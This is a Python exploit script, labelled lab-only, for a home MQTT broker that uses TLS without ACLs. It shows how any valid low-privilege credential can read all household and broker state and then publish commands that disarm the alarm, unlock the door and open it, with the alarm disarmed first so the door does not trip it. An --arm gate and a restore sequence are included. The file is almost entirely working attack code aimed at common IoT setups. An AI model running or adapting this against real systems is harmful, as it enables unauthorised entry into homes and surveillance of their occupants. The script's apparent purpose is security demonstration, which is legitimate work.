#!/usr/bin/env python3
"""no_acl_takeover.py — LAB USE ONLY. No-ACL house takeover (TLS intact).

Against the config_no_acl scenario (TLS on 8883, password auth, but NO ACLs),
this shows that authorization is the only thing missing — and its absence is
total. TLS means credentials CANNOT be sniffed, so there is no capture phase:
the attacker is assumed to already hold *some* valid credential. The point is
that *any* credential is enough.

On the hardened broker (config_no_identity_binding, dynamic-security) a guest
may only open/close the door and a device may only touch its own topics. On
config_no_acl the password file is flat and there is no acl_file, so every
authenticated client has full pub/sub. A credential meant to be low-privilege
(a guest password, or one extracted from a stolen device's secrets.h) can:

  - READ all household state (smarthome/#) and broker internals ($SYS/#);
  - COMMAND everything: DISARM the alarm, UNLOCK and OPEN the door, drive the
    LED. Disarm first — opening a *locked* door trips the alarm
    (firmware/esp32-clients/src/devices/door.cpp).

Attacker model: on the LAN, TLS to 8883, trusts the public CA, holds ONE valid
credential (any role), not the broker admin, no firmware/physical access.
Bring the credential with --user/--password; nothing is written to disk.

Safety: reading is the default and harmless. Actuation (--takeover / --restore)
is gated behind --arm. --restore is the undo: CLOSE -> LOCK -> ARM -> LED OFF.

Usage:
  # read-only: connect as a low-priv account, dump everything it can see
  MQTT_TAKEOVER_PASSWORD=... python3 no_acl_takeover.py --user guest

  # full break-in (gated): disarm, unlock, open
  MQTT_TAKEOVER_PASSWORD=... python3 no_acl_takeover.py --user guest --takeover --arm

  # undo
  MQTT_TAKEOVER_PASSWORD=... python3 no_acl_takeover.py --user guest --restore --arm
"""
from __future__ import annotations

import argparse
import getpass
import os
import ssl
import sys
import threading
import time
from datetime import datetime
from typing import List, Optional, Tuple

# ── TARGET / ACTIONS ──────────────────────────────────────────────────────
BROKER_IP: str = "192.168.0.16"
HOSTNAME: str = "pi5mqttserver.local"    # cert SAN covers this name and the IP
PORT: int = 8883                         # TLS — credentials are NOT sniffable
CA_FILE: str = os.path.expanduser("~/mqtt-ca/ca.crt")

STATE_WILDCARD: str = "smarthome/#"      # no ACL -> read all household state
SYS_WILDCARD: str = "$SYS/#"             # no ACL -> read broker internals too

# (topic, payload) command steps. Disarm BEFORE opening a locked door.
TAKEOVER_SEQUENCE: List[Tuple[str, str]] = [
    ("smarthome/alarm/actions", "DISARM"),
    ("smarthome/door/lock", "UNLOCK"),
    ("smarthome/door/position", "OPEN"),
]
# Undo. LOCK is rejected while the door is open, so CLOSE first.
RESTORE_SEQUENCE: List[Tuple[str, str]] = [
    ("smarthome/door/position", "CLOSED"),
    ("smarthome/door/lock", "LOCK"),
    ("smarthome/alarm/actions", "ARM"),
    ("smarthome/led/actions", "OFF"),
]

QOS: int = 1
CONNECT_TIMEOUT: int = 10
PUB_TIMEOUT: int = 5


def _teardown(c) -> None:
    if c is None:
        return
    try:
        c.loop_stop()
        c.disconnect()
    except Exception:
        pass


def connect_tls(user: str, password: Optional[str], host: str, ca_file: str):
    """Connect over TLS with a bring-your-own credential; wait for CONNACK."""
    import paho.mqtt.client as mqtt

    state: dict[str, object] = {"rc": None}
    ev = threading.Event()

    def on_connect(client, userdata, flags, reason_code, properties):
        state["rc"] = reason_code
        ev.set()

    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="",
                    clean_session=True, reconnect_on_failure=False)
    c.username_pw_set(user, password)
    try:
        c.tls_set(ca_certs=ca_file, cert_reqs=ssl.CERT_REQUIRED)
    except Exception as e:
        print(f"[takeover] TLS setup failed (CA {ca_file!r}): {type(e).__name__}: {e}",
              file=sys.stderr, flush=True)
        return None
    c.on_connect = on_connect
    try:
        c.connect(host, PORT, keepalive=60)
    except Exception as e:
        print(f"[takeover] FAILED to connect: {type(e).__name__}: {e}",
              file=sys.stderr, flush=True)
        return None
    c.loop_start()
    if not ev.wait(CONNECT_TIMEOUT):
        print(f"[takeover] no CONNACK within {CONNECT_TIMEOUT}s", file=sys.stderr, flush=True)
        _teardown(c)
        return None
    rc = state["rc"]
    if rc.is_failure:  # type: ignore[union-attr]
        print(f"[takeover] authentication REFUSED: {rc}", file=sys.stderr, flush=True)
        _teardown(c)
        return None
    print(f"[takeover] authenticated to {host}:{PORT} as {user!r} over TLS ({rc}).",
          file=sys.stderr, flush=True)
    return c


def dump_state(client, timeout: int) -> None:
    """Subscribe smarthome/# and $SYS/# and print what a no-ACL cred can read."""
    def on_message(client, userdata, msg):
        ts = datetime.now().strftime("%H:%M:%S")
        payload = msg.payload.decode("utf-8", "replace")
        print(f"  {ts}  {msg.topic}: {payload!r} (retain={int(msg.retain)})",
              file=sys.stderr, flush=True)

    client.on_message = on_message
    client.subscribe([(STATE_WILDCARD, QOS), (SYS_WILDCARD, QOS)])
    print(f"[read] subscribed {STATE_WILDCARD} and {SYS_WILDCARD}; listening {timeout}s "
          f"(no ACL = a low-priv cred sees everything)...", file=sys.stderr, flush=True)
    time.sleep(timeout)


def run_sequence(client, sequence: List[Tuple[str, str]], label: str) -> None:
    for topic, payload in sequence:
        info = client.publish(topic, payload=payload, qos=QOS, retain=False)
        try:
            info.wait_for_publish(timeout=PUB_TIMEOUT)
            ok = info.is_published()
        except Exception:
            ok = False
        print(f"[{label}] {topic} <- {payload!r} {'sent' if ok else 'NOT confirmed'}",
              file=sys.stderr, flush=True)


# ══ MAIN ════════════════════════════════════════════════════════════════════
def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="no-ACL house takeover over TLS (any valid credential owns the house)")
    p.add_argument("--user", required=True,
                   help="a valid (even low-privilege) MQTT username")
    p.add_argument("--password",
                   help="password for --user (else $MQTT_TAKEOVER_PASSWORD / prompt)")
    p.add_argument("--host", default=HOSTNAME,
                   help=f"broker host, must match the cert SAN (default {HOSTNAME})")
    p.add_argument("--ca", default=CA_FILE, help=f"CA cert file (default {CA_FILE})")
    p.add_argument("--read-timeout", type=int, default=5,
                   help="seconds to listen on smarthome/# + $SYS/# (default 5)")
    p.add_argument("--takeover", action="store_true",
                   help="actuate the break-in: DISARM -> UNLOCK -> OPEN (needs --arm)")
    p.add_argument("--restore", action="store_true",
                   help="undo: CLOSE -> LOCK -> ARM -> LED OFF (needs --arm)")
    p.add_argument("--arm", action="store_true",
                   help="safety gate required to actuate (--takeover/--restore)")
    return p.parse_args()


def main() -> int:
    args = parse_args()

    print("=" * 68, file=sys.stderr, flush=True)
    print(" no-ACL house takeover over TLS — LAB USE ONLY", file=sys.stderr, flush=True)
    print(f" Target : {args.host}:{PORT} (TLS; {BROKER_IP})", file=sys.stderr, flush=True)
    print(f" As     : {args.user!r} (any valid credential suffices)", file=sys.stderr, flush=True)
    print("=" * 68, file=sys.stderr, flush=True)

    actuating = args.takeover or args.restore
    if actuating and not args.arm:
        print("[refused] --takeover/--restore actuate real devices (unlock the door, "
              "disarm the alarm). Re-run with --arm; undo with --restore --arm.",
              file=sys.stderr, flush=True)
        return 2

    password = args.password or os.environ.get("MQTT_TAKEOVER_PASSWORD") \
        or getpass.getpass(f"MQTT password for {args.user!r}: ")

    client = connect_tls(args.user, password, args.host, args.ca)
    if client is None:
        return 1

    try:
        dump_state(client, args.read_timeout)
        if args.restore:
            print("[restore] undoing: CLOSE -> LOCK -> ARM -> LED OFF.",
                  file=sys.stderr, flush=True)
            run_sequence(client, RESTORE_SEQUENCE, "restore")
        if args.takeover:
            print("[WARNING] actuating break-in now: DISARM -> UNLOCK -> OPEN. "
                  "Undo with --restore --arm.", file=sys.stderr, flush=True)
            run_sequence(client, TAKEOVER_SEQUENCE, "takeover")
        if not actuating:
            print("[read-only] done. Add --takeover --arm to actuate, or --restore --arm "
                  "to undo.", file=sys.stderr, flush=True)
    finally:
        _teardown(client)
    return 0


if __name__ == "__main__":
    sys.exit(main())
